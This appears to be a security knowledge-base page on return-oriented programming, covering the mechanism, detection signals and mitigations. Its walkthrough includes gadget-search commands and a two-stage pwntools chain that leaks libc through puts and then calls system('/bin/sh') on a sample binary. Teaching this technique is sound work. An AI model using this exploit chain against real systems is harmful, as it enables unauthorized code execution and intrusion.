# Return-Oriented Programming (ROP)

> Chain short instruction sequences ("gadgets") already present in executable memory, each ending in `ret`, using the stack as a synthetic instruction pointer to perform arbitrary computation without injecting code.

## Mechanism

!!! note
    NX/DEP makes the stack and heap non-executable, defeating classic shellcode
    injection. ROP sidesteps this entirely: it never executes attacker-supplied
    bytes as code. Instead it reuses **existing** executable bytes. The invariant
    is the behaviour of `ret`: it pops one word off the stack into `rip`. So if
    an attacker controls a run of stack memory (e.g. via a stack overflow), they
    control a *list of addresses*. Each address points at a short "gadget" — a
    few useful instructions terminated by `ret`. When the first gadget's `ret`
    fires, it pops the next address, which is the next gadget, whose `ret` pops
    the one after, and so on. The stack thereby acts as a second instruction
    pointer, and the gadget sequence is a new program assembled from fragments of
    the victim's own (or libc's) code.

By selecting gadgets like `pop rdi; ret` to load argument registers, then the
address of a function, an attacker can call arbitrary functions — most commonly
`system("/bin/sh")` or a `mprotect`+shellcode or `execve` chain — entirely from
trusted, executable pages.

## Walkthrough

**1. Enumerate gadgets** with ROPgadget or `objdump`:

```bash
ROPgadget --binary ./vuln | grep ': pop rdi ; ret'
# 0x00000000004007c3 : pop rdi ; ret
ROPgadget --binary ./vuln | grep ': ret$'
# 0x000000000040052e : ret
```

In gdb (pwndbg/peda) you can search interactively:

```text
pwndbg> rop --grep 'pop rdi'
0x4007c3: pop rdi; ret
```

**2. Build a chain** in pwntools. The `ROP` object resolves gadgets and packs
addresses for you:

```python
from pwn import *

elf  = context.binary = ELF('./vuln')
libc = elf.libc
rop  = ROP(elf)

rop.raw(b'A' * 40)                 # padding to saved RIP
rop.call(elf.plt['puts'], [elf.got['puts']])   # leak a libc address
rop.call(elf.sym['main'])          # return to main to re-exploit with libc base
print(rop.dump())                  # human-readable view of the chain
```

??? example "rop.dump() output"
    ```
    0x0028: 0x00000000004007c3 pop rdi; ret
    0x0030: 0x0000000000601018 [arg0] rdi = got.puts
    0x0038: 0x0000000000400500 puts
    0x0040: 0x0000000000400631 main()
    ```

**3. Stage two** — once `puts` leaks libc's runtime address, subtract the symbol
offset to get the libc base, then a second chain calls `system("/bin/sh")`:

```python
libc.address = leak - libc.sym['puts']
rop2 = ROP(libc)
rop2.raw(rop2.find_gadget(['ret'])[0])   # 16-byte stack alignment for movaps
rop2.system(next(libc.search(b'/bin/sh\x00')))
```

This pattern (leak via `puts@plt` + `puts@got`, then ret2libc) is the standard
NX+ASLR defeat. See [ret2libc](ret2libc.md) for the second stage and
[ret2csu](ret2csu.md) / [ret2syscall](ret2syscall.md) for register-control and
syscall variants.

## Detection

- Control-flow that returns into the middle of functions or chains many short
  `ret`-terminated sequences is anomalous; **gadget density** and
  unbalanced call/ret ratios are classic CFI/heuristic signals.
- High `ret` frequency with destinations that are not call-preceded ("call-ret
  pairing" violations) is a common shadow-stack / CFI detection.

## Mitigation

- [Intel CET shadow stack](../mitigation/intel-cet-shadow-stack.md) keeps a
  protected copy of return addresses; any ROP `ret` to a forged address
  mismatches and faults — the strongest hardware mitigation.
- [ASLR](../mitigation/address-space-layout-randomization.md) forces an address
  leak before gadget addresses are known (PIE randomises the main image too).
- [NX/DEP](../mitigation/no-execute-data-execution-prevention.md) is what makes
  ROP necessary, but combined with CFI it raises the bar substantially.
- Stack canaries break the overflow that delivers most ROP chains.

## References

- [ired.team — ROP / Return-Oriented Programming chaining](https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/rop-chaining-return-oriented-programming)
- [ROP Emporium — ret2win challenge](https://ropemporium.com/challenge/ret2win.html)
